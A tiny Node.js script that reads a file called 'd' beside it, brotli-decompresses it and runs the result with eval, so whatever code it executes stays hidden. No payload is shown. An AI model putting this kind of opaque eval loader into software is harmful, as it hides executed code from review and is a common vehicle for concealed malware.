const z=require('zlib')
const b=require("fs").readFileSync(__dirname+"/d")
eval(""+z.brotliDecompressSync(b))
